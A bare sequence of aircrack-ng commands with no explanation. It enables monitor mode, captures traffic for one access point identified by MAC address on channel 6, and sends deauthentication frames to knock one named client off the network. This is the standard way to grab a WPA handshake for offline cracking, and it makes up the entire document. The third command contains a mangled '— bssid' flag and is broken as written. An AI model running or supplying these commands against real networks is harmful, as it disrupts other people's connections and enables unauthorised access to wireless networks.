airmon-ng start wlan0

airodump-ng mon0

airodump-ng -c 6 — bssid 9C:5C:8E:C9:AB:C0 -w file mon0


aireplay-ng -0 2 -a 9C:5C:8E:C9:AB:C0 -c 64:BC:0C:48:97:F7 mon0